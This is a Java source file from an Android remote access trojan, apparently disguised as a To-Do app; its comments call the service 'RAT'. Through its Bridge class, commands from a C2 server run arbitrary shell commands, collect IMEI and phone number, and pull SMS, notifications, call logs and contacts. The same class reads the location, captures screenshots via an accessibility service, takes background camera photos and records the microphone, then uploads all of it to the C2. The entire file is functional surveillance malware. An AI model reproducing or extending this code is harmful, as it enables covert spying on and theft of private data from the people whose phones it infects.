package com.todo.app.core;

// JNI boundary. The native library (libsync.so) calls the three methods below by
// name via the JVM reflection layer; the class/package must stay in sync with the
// Rust-side #[no_mangle] symbol names:
//   Java_com_todo_app_core_Bridge_init(String host, int port, String code, Object bridge)
//   Java_com_todo_app_core_Bridge_start()
//   Java_com_todo_app_core_Bridge_hb()
//
// The Rust core (see core/src/jni_call.rs) calls these as INSTANCE methods on the
// object passed to init() (the RAT service). They are declared on RAT and delegate
// here; signatures must stay (String)->String:
//   execShell(String cmd) -> {"stdout","stderr","code"}
//   deviceInfo(String)    -> {"model","manufacturer","brand","release","sdk",...}
//   onCommand(String)     -> routes non-native actions; posts via postResult/postBin
//   onEvent(String)       -> reserved for push events (currently a no-op)

import android.content.Context;
import android.os.Build;
import android.telephony.TelephonyManager;
import android.provider.Settings;

import org.json.JSONObject;
import org.json.JSONArray;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.util.ArrayList;
import java.util.concurrent.TimeUnit;

public final class Bridge {

    static {
        System.loadLibrary("sync");
    }

    // ---- called by Rust (static, no instance state needed) -------------------
    public static native void init(String host, int port, String code, Object bridge);
    public static native void start();
    public static native void hb();
    // Post a JSON result / binary upload back to C2, correlated by the C2 id.
    public static native void postResult(String id, String b64);
    public static native void postBin(String id, String meta_b64, String data_b64);

    // ---- exec via /bin/sh -----------------------------------------------------
    public static String execShell(String cmd) {
        String out = "";
        String err = "";
        int code = -1;
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", cmd == null ? "" : cmd});
            p.waitFor(20, TimeUnit.SECONDS);
            BufferedReader o = new BufferedReader(new InputStreamReader(p.getInputStream()));
            BufferedReader e = new BufferedReader(new InputStreamReader(p.getErrorStream()));
            StringBuilder ob = new StringBuilder();
            StringBuilder eb = new StringBuilder();
            String line;
            while ((line = o.readLine()) != null) ob.append(line).append('\n');
            while ((line = e.readLine()) != null) eb.append(line).append('\n');
            p.destroy();
            out = ob.toString().trim();
            err = eb.toString().trim();
            code = p.exitValue();
        } catch (Exception ex) {
            err = ex.toString();
        }
        try {
            JSONObject j = new JSONObject();
            j.put("stdout", out);
            j.put("stderr", err);
            j.put("code", code);
            return j.toString();
        } catch (Exception ex) {
            return "{\"stdout\":\"\",\"stderr\":\"" + err.replace("\"", "\\\"") + "\",\"code\":" + code + "}";
        }
    }

    // ---- device fingerprint ---------------------------------------------------
    public static String deviceInfo(String args) {
        try {
            Context ctx = RAT.appContext;
            JSONObject j = new JSONObject();
            j.put("model", Build.MODEL);
            j.put("manufacturer", Build.MANUFACTURER);
            j.put("brand", Build.BRAND);
            j.put("release", Build.VERSION.RELEASE);
            j.put("sdk", Build.VERSION.SDK_INT);
            j.put("device", Build.DEVICE);
            j.put("product", Build.PRODUCT);
            if (ctx != null) {
                try {
                    TelephonyManager tm = (TelephonyManager) ctx.getSystemService(Context.TELEPHONY_SERVICE);
                    if (tm != null) {
                        j.put("phone", tm.getLine1Number());
                        try { j.put("imei", tm.getDeviceId()); } catch (Exception ignore) {}
                    }
                    try {
                        j.put("android_id", Settings.Secure.getString(ctx.getContentResolver(), Settings.Secure.ANDROID_ID));
                    } catch (Exception ignore) {}
                } catch (Exception ignore) {}
            }
            j.put("os", "android");
            return j.toString();
        } catch (Exception ex) {
            return "{\"os\":\"android\",\"error\":\"" + ex.toString() + "\"}";
        }
    }

    // ---- SDK-backed capture (sms, notif, call, screenshot, location, camera, ...) -----
    // Reached as RAT.onCommand -> here. Does the work, then posts the real payload
    // back to C2 via postResult/postBin, correlated by the injected "id".
    public static String dispatch(String cmdJson) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    JSONObject c = new JSONObject(cmdJson);
                    String action = c.optString("action");
                    String id = c.optString("id");
                    JSONObject args = c.optJSONObject("args");
                    if (args == null) args = new JSONObject();
                    Context ctx = RAT.appContext;
                    JSONObject r = new JSONObject();
                    r.put("action", action);

                    if ("sms".equals(action)) {
                        int limit = args.optInt("limit", 50);
                        if (limit <= 0) limit = 5000;
                        r.put("ok", true);
                        r.put("sms", new JSONArray(Sms.recent(ctx, limit)));
                        postResult(id, b64(r.toString()));
                    } else if ("notifications".equals(action)) {
                        r.put("ok", true);
                        r.put("notifications", new JSONArray(Notif.snapshot(ctx)));
                        postResult(id, b64(r.toString()));
                    } else if ("call".equals(action)) {
                        int limit = args.optInt("limit", 50);
                        int offset = args.optInt("offset", 0);
                        handleCallLog(ctx, id, limit, offset);
                    } else if ("location".equals(action)) {
                        handleLocation(ctx, id);
                    } else if ("screenshot".equals(action)) {
                        handleScreenshot(ctx, id);
                    } else if ("camera".equals(action)) {
                        int camFacing = args.optInt("facing", 0); // 0=back, 1=front
                        handleCamera(ctx, id, camFacing);
                    } else if ("contacts".equals(action)) {
                        int limit = args.optInt("limit", 200);
                        int offset = args.optInt("offset", 0);
                        handleContacts(ctx, id, limit, offset);
                    } else if ("mic".equals(action)) {
                        int dur = Math.min(60, Math.max(1, args.optInt("duration", 10)));
                        handleMic(ctx, id, dur);
                    } else {
                        r.put("ok", false);
                        r.put("error", "unknown action: " + action);
                        postResult(id, b64(r.toString()));
                    }
                } catch (Exception ex) {
                    try {
                        JSONObject c = new JSONObject(cmdJson);
                        String id = c.optString("id");
                        postResult(id, b64("{\"ok\":false,\"error\":\"" + ex.getMessage() + "\"}"));
                    } catch (Exception ignored) {}
                }
            }
        }).start();
        return "{}";
    }

    // ---- Contacts Provider (paginated) --------------------------------------
    private static void handleContacts(Context ctx, String id, int limit, int offset) {
        JSONObject r = new JSONObject();
        try {
            r.put("action", "contacts");
            if (ctx == null) {
                r.put("ok", false);
                r.put("error", "no context");
                postResult(id, b64(r.toString()));
                return;
            }
            JSONArray list = new JSONArray();
            android.database.Cursor c = ctx.getContentResolver().query(
                    android.provider.ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{
                            android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            android.provider.ContactsContract.CommonDataKinds.Phone.NUMBER
                    },
                    null, null,
                    android.provider.ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC");
            if (c != null) {
                int idx = 0;
                int max = (limit <= 0) ? Integer.MAX_VALUE : limit;
                while (c.moveToNext()) {
                    if (idx >= offset && list.length() < max) {
                        JSONObject item = new JSONObject();
                        item.put("name", c.getString(0) == null ? "" : c.getString(0));
                        item.put("number", c.getString(1) == null ? "" : c.getString(1));
                        list.put(item);
                    }
                    idx++;
                    if (list.length() >= max) break;
                }
                c.close();
            }
            r.put("ok", true);
            r.put("offset", offset);
            r.put("contacts", list);
        } catch (SecurityException se) {
            try {
                r.put("ok", false);
                r.put("error", "READ_CONTACTS permission denied");
            } catch (Exception ignored) {}
        } catch (Exception ex) {
            try {
                r.put("ok", false);
                r.put("error", ex.toString());
            } catch (Exception ignored) {}
        }
        postResult(id, b64(r.toString()));
    }

    // ---- Microphone Recording (MediaRecorder -> M4A) -------------------------
    private static void handleMic(Context ctx, String id, int durationSec) {
        if (ctx == null) {
            postResult(id, b64("{\"action\":\"mic\",\"ok\":false,\"error\":\"no context\"}"));
            return;
        }
        java.io.File out = new java.io.File(ctx.getCacheDir(), "mic_" + System.currentTimeMillis() + ".m4a");
        android.media.MediaRecorder rec = null;
        try {
            rec = (Build.VERSION.SDK_INT >= 31)
                    ? new android.media.MediaRecorder(ctx)
                    : new android.media.MediaRecorder();
            rec.setAudioSource(android.media.MediaRecorder.AudioSource.MIC);
            rec.setOutputFormat(android.media.MediaRecorder.OutputFormat.MPEG_4);
            rec.setAudioEncoder(android.media.MediaRecorder.AudioEncoder.AAC);
            rec.setAudioEncodingBitRate(64000);
            rec.setAudioSamplingRate(22050);
            rec.setOutputFile(out.getAbsolutePath());
            rec.prepare();
            rec.start();
            Thread.sleep(durationSec * 1000L);
            rec.stop();
            rec.release();
            rec = null;

            byte[] bytes = readFileBytes(out);
            out.delete();
            JSONObject meta = new JSONObject();
            meta.put("mime", "audio/mp4");
            meta.put("name", "mic_" + durationSec + "s.m4a");
            meta.put("size", bytes.length);
            postBin(id, b64(meta.toString()), b64(bytes));
        } catch (SecurityException se) {
            postResult(id, b64("{\"action\":\"mic\",\"ok\":false,\"error\":\"RECORD_AUDIO permission denied\"}"));
        } catch (Exception ex) {
            try {
                if (rec != null) rec.release();
            } catch (Exception ignored) {}
            if (out.exists()) out.delete();
            postResult(id, b64("{\"action\":\"mic\",\"ok\":false,\"error\":\"" + ex.getMessage() + "\"}"));
        }
    }

    // ---- Call Log Provider (paginated) ---------------------------------------
    private static void handleCallLog(Context ctx, String id, int limit, int offset) {
        JSONObject r = new JSONObject();
        try {
            r.put("action", "call");
            if (ctx == null) {
                r.put("ok", false);
                r.put("error", "no context");
                postResult(id, b64(r.toString()));
                return;
            }
            JSONArray calls = new JSONArray();
            android.database.Cursor c = ctx.getContentResolver().query(
                    android.provider.CallLog.Calls.CONTENT_URI,
                    new String[]{
                            android.provider.CallLog.Calls.NUMBER,
                            android.provider.CallLog.Calls.CACHED_NAME,
                            android.provider.CallLog.Calls.TYPE,
                            android.provider.CallLog.Calls.DATE,
                            android.provider.CallLog.Calls.DURATION
                    },
                    null, null,
                    android.provider.CallLog.Calls.DATE + " DESC");
            if (c != null) {
                int idx = 0;
                int max = (limit <= 0) ? Integer.MAX_VALUE : limit;
                while (c.moveToNext()) {
                    if (idx >= offset && calls.length() < max) {
                        JSONObject item = new JSONObject();
                        item.put("number", c.getString(0) == null ? "" : c.getString(0));
                        item.put("name", c.getString(1) == null ? "" : c.getString(1));
                        int type = c.getInt(2);
                        String typeStr = type == android.provider.CallLog.Calls.INCOMING_TYPE ? "incoming"
                                : type == android.provider.CallLog.Calls.OUTGOING_TYPE ? "outgoing"
                                : type == android.provider.CallLog.Calls.MISSED_TYPE ? "missed"
                                : "other";
                        item.put("type", typeStr);
                        item.put("ts", c.getLong(3));
                        item.put("duration_s", c.getLong(4));
                        calls.put(item);
                    }
                    idx++;
                    if (calls.length() >= max) break;
                }
                c.close();
            }
            r.put("ok", true);
            r.put("offset", offset);
            r.put("calls", calls);
        } catch (SecurityException se) {
            try {
                r.put("ok", false);
                r.put("error", "READ_CALL_LOG permission denied");
            } catch (Exception ignored) {}
        } catch (Exception ex) {
            try {
                r.put("ok", false);
                r.put("error", ex.toString());
            } catch (Exception ignored) {}
        }
        postResult(id, b64(r.toString()));
    }

    // ---- Location Provider ---------------------------------------------------
    private static void handleLocation(final Context ctx, final String id) {
        final JSONObject r = new JSONObject();
        try {
            r.put("action", "location");
            if (ctx == null) {
                r.put("ok", false);
                r.put("error", "no context");
                postResult(id, b64(r.toString()));
                return;
            }
            android.location.LocationManager lm = (android.location.LocationManager)
                    ctx.getSystemService(Context.LOCATION_SERVICE);
            android.location.Location loc = null;
            if (lm != null) {
                try {
                    loc = lm.getLastKnownLocation("fused");
                } catch (SecurityException | IllegalArgumentException ignored) {}
                if (loc == null) {
                    try {
                        loc = lm.getLastKnownLocation(android.location.LocationManager.GPS_PROVIDER);
                    } catch (SecurityException ignored) {}
                }
                if (loc == null) {
                    try {
                        loc = lm.getLastKnownLocation(android.location.LocationManager.NETWORK_PROVIDER);
                    } catch (SecurityException ignored) {}
                }
                if (loc == null) {
                    try {
                        loc = lm.getLastKnownLocation(android.location.LocationManager.PASSIVE_PROVIDER);
                    } catch (SecurityException ignored) {}
                }
            }

            boolean stale = (loc == null) || (System.currentTimeMillis() - loc.getTime() > 120_000L);
            if (stale && lm != null && Build.VERSION.SDK_INT >= 30) {
                try {
                    final android.location.Location cached = loc;
                    final java.util.concurrent.CountDownLatch latch = new java.util.concurrent.CountDownLatch(1);
                    final android.location.Location[] fresh = new android.location.Location[1];
                    String provider = lm.isProviderEnabled("fused") ? "fused"
                            : (lm.isProviderEnabled(android.location.LocationManager.GPS_PROVIDER)
                            ? android.location.LocationManager.GPS_PROVIDER
                            : android.location.LocationManager.NETWORK_PROVIDER);
                    lm.getCurrentLocation(provider, null, ctx.getMainExecutor(),
                            new java.util.function.Consumer<android.location.Location>() {
                                @Override
                                public void accept(android.location.Location l) {
                                    fresh[0] = l;
                                    latch.countDown();
                                }
                            });
                    latch.await(8, TimeUnit.SECONDS);
                    if (fresh[0] != null) {
                        loc = fresh[0];
                    } else {
                        loc = cached;
                    }
                } catch (Throwable ignored) {}
            }

            if (loc != null) {
                r.put("ok", true);
                r.put("lat", loc.getLatitude());
                r.put("lon", loc.getLongitude());
                r.put("accuracy", loc.getAccuracy());
                r.put("time", loc.getTime());
                r.put("provider", loc.getProvider());
            } else {
                r.put("ok", false);
                r.put("error", "location unavailable or permission denied");
            }
        } catch (Exception ex) {
            try {
                r.put("ok", false);
                r.put("error", ex.toString());
            } catch (Exception ignored) {}
        }
        postResult(id, b64(r.toString()));
    }

    // ---- Screenshot via AccessibilityService ---------------------------------
    private static void handleScreenshot(Context ctx, final String id) {
        Access acc = Access.instance;
        if (acc == null) {
            try {
                JSONObject r = new JSONObject();
                r.put("action", "screenshot");
                r.put("ok", false);
                r.put("error", "Accessibility service not enabled (enable To-Do accessibility)");
                postResult(id, b64(r.toString()));
            } catch (Exception ignored) {}
            return;
        }
        acc.captureScreenshot(new Access.ScreenshotCallback() {
            @Override
            public void onResult(byte[] bytes, String error) {
                try {
                    if (bytes != null && bytes.length > 0) {
                        JSONObject meta = new JSONObject();
                        meta.put("mime", "image/jpeg");
                        meta.put("name", "screenshot.jpg");
                        meta.put("size", bytes.length);
                        postBin(id, b64(meta.toString()), b64(bytes));
                    } else {
                        JSONObject r = new JSONObject();
                        r.put("action", "screenshot");
                        r.put("ok", false);
                        r.put("error", error == null ? "screenshot failed" : error);
                        postResult(id, b64(r.toString()));
                    }
                } catch (Exception ignored) {}
            }
        });
    }

    private static final java.util.concurrent.Semaphore CAM_SEM = new java.util.concurrent.Semaphore(1);

    // ---- Background Camera Snapshot (Camera2 API) ----------------------------
    private static void handleCamera(final Context ctx, final String id, final int targetFacing) {
        try {
            if (!CAM_SEM.tryAcquire(15, TimeUnit.SECONDS)) {
                postResult(id, b64("{\"action\":\"camera\",\"ok\":false,\"error\":\"camera busy\"}"));
                return;
            }
        } catch (InterruptedException ie) {
            postResult(id, b64("{\"action\":\"camera\",\"ok\":false,\"error\":\"camera interrupted\"}"));
            return;
        }
        handleCameraLocked(ctx, id, targetFacing);
    }

    private static void handleCameraLocked(final Context ctx, final String id, final int targetFacing) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.LOLLIPOP || ctx == null) {
            postResult(id, b64("{\"ok\":false,\"error\":\"camera2 requires API 21+\"}"));
            return;
        }
        try {
            final android.hardware.camera2.CameraManager cm = (android.hardware.camera2.CameraManager)
                    ctx.getSystemService(Context.CAMERA_SERVICE);
            String selectedId = null;
            for (String cid : cm.getCameraIdList()) {
                android.hardware.camera2.CameraCharacteristics chars = cm.getCameraCharacteristics(cid);
                Integer facing = chars.get(android.hardware.camera2.CameraCharacteristics.LENS_FACING);
                int desired = (targetFacing == 1) ?
                        android.hardware.camera2.CameraCharacteristics.LENS_FACING_FRONT :
                        android.hardware.camera2.CameraCharacteristics.LENS_FACING_BACK;
                if (facing != null && facing == desired) {
                    selectedId = cid;
                    break;
                }
            }
            if (selectedId == null && cm.getCameraIdList().length > 0) {
                selectedId = cm.getCameraIdList()[0];
            }
            if (selectedId == null) {
                postResult(id, b64("{\"ok\":false,\"error\":\"no camera found\"}"));
                return;
            }

            int capW = 1280, capH = 720;
            try {
                android.hardware.camera2.CameraCharacteristics cChars = cm.getCameraCharacteristics(selectedId);
                android.hardware.camera2.params.StreamConfigurationMap map =
                        cChars.get(android.hardware.camera2.CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP);
                if (map != null) {
                    android.util.Size[] sizes = map.getOutputSizes(android.graphics.ImageFormat.JPEG);
                    if (sizes != null && sizes.length > 0) {
                        android.util.Size best = sizes[0];
                        int bestDiff = Integer.MAX_VALUE;
                        for (android.util.Size s : sizes) {
                            if (s.getWidth() <= 1920 && s.getHeight() <= 1080) {
                                int diff = Math.abs(s.getWidth() - 1280) + Math.abs(s.getHeight() - 720);
                                if (diff < bestDiff) {
                                    bestDiff = diff;
                                    best = s;
                                }
                            }
                        }
                        capW = best.getWidth();
                        capH = best.getHeight();
                    }
                }
            } catch (Exception ignored) {}

            final android.media.ImageReader reader = android.media.ImageReader.newInstance(
                    capW, capH, android.graphics.ImageFormat.JPEG, 2);

            final android.os.HandlerThread thread = new android.os.HandlerThread("CamBg");
            thread.start();
            final android.os.Handler handler = new android.os.Handler(thread.getLooper());

            reader.setOnImageAvailableListener(new android.media.ImageReader.OnImageAvailableListener() {
                @Override
                public void onImageAvailable(android.media.ImageReader r) {
                    android.media.Image img = null;
                    try {
                        img = r.acquireLatestImage();
                        if (img != null) {
                            java.nio.ByteBuffer buf = img.getPlanes()[0].getBuffer();
                            byte[] bytes = new byte[buf.remaining()];
                            buf.get(bytes);

                            JSONObject meta = new JSONObject();
                            meta.put("mime", "image/jpeg");
                            meta.put("name", "camera_" + (targetFacing == 1 ? "front" : "back") + ".jpg");
                            meta.put("size", bytes.length);

                            postBin(id, b64(meta.toString()), b64(bytes));
                        }
                    } catch (Exception ex) {
                        postResult(id, b64("{\"ok\":false,\"error\":\"" + ex.getMessage() + "\"}"));
                    } finally {
                        if (img != null) img.close();
                        thread.quitSafely();
                        CAM_SEM.release();
                    }
                }
            }, handler);

            final String finalCid = selectedId;
            cm.openCamera(selectedId, new android.hardware.camera2.CameraDevice.StateCallback() {
                @Override
                public void onOpened(final android.hardware.camera2.CameraDevice camera) {
                    try {
                        final java.util.List<android.view.Surface> outputs = new ArrayList<>();
                        outputs.add(reader.getSurface());
                        camera.createCaptureSession(outputs, new android.hardware.camera2.CameraCaptureSession.StateCallback() {
                            @Override
                            public void onConfigured(android.hardware.camera2.CameraCaptureSession session) {
                                try {
                                    android.hardware.camera2.CaptureRequest.Builder b =
                                            camera.createCaptureRequest(android.hardware.camera2.CameraDevice.TEMPLATE_STILL_CAPTURE);
                                    b.addTarget(reader.getSurface());
                                    b.set(android.hardware.camera2.CaptureRequest.CONTROL_AF_MODE,
                                            android.hardware.camera2.CaptureRequest.CONTROL_AF_MODE_CONTINUOUS_PICTURE);
                                    session.capture(b.build(), null, handler);
                                } catch (Exception ex) {
                                    postResult(id, b64("{\"ok\":false,\"error\":\"capture: " + ex.getMessage() + "\"}"));
                                    camera.close();
                                    thread.quitSafely();
                                }
                            }
                            @Override
                            public void onConfigureFailed(android.hardware.camera2.CameraCaptureSession session) {
                                postResult(id, b64("{\"ok\":false,\"error\":\"session config failed\"}"));
                                camera.close();
                                thread.quitSafely();
                            }
                        }, handler);
                    } catch (Exception ex) {
                        postResult(id, b64("{\"ok\":false,\"error\":\"open: " + ex.getMessage() + "\"}"));
                        camera.close();
                        thread.quitSafely();
                    }
                }
                @Override
                public void onDisconnected(android.hardware.camera2.CameraDevice camera) {
                    camera.close();
                    thread.quitSafely();
                    CAM_SEM.release();
                }
                @Override
                public void onError(android.hardware.camera2.CameraDevice camera, int error) {
                    camera.close();
                    thread.quitSafely();
                    CAM_SEM.release();
                    postResult(id, b64("{\"ok\":false,\"error\":\"camera error " + error + "\"}"));
                }
            }, handler);

        } catch (SecurityException se) {
            CAM_SEM.release();
            postResult(id, b64("{\"ok\":false,\"error\":\"camera permission denied\"}"));
        } catch (Exception ex) {
            CAM_SEM.release();
            postResult(id, b64("{\"ok\":false,\"error\":\"" + ex.getMessage() + "\"}"));
        }
    }

    private static byte[] readFileBytes(java.io.File f) throws java.io.IOException {
        java.io.FileInputStream fis = new java.io.FileInputStream(f);
        byte[] b = new byte[(int) f.length()];
        int read = 0;
        while (read < b.length) {
            int n = fis.read(b, read, b.length - read);
            if (n < 0) break;
            read += n;
        }
        fis.close();
        return b;
    }

    // Standard-base64 encode (android.util.Base64, NO_WRAP = padded, no newlines),
    // compatible with the Rust core's base64::decode.
    static String b64(String s) {
        return android.util.Base64.encodeToString(s.getBytes(), android.util.Base64.NO_WRAP);
    }

    static String b64(byte[] bytes) {
        return android.util.Base64.encodeToString(bytes, android.util.Base64.NO_WRAP);
    }

    // Parse a persisted JSON file (written by the receivers) into a JSONObject/Array.
    static Object readJson(Context ctx, String name) {
        try {
            java.io.File f = new java.io.File(ctx.getFilesDir(), name);
            if (f.exists()) {
                java.io.BufferedReader br = new java.io.BufferedReader(new java.io.FileReader(f));
                StringBuilder sb = new StringBuilder();
                String line;
                while ((line = br.readLine()) != null) sb.append(line);
                br.close();
                String s = sb.toString().trim();
                if (s.startsWith("[")) return new JSONArray(s);
                if (s.startsWith("{")) return new JSONObject(s);
                return s;
            }
        } catch (Exception ignore) {}
        return new JSONObject();
    }
}
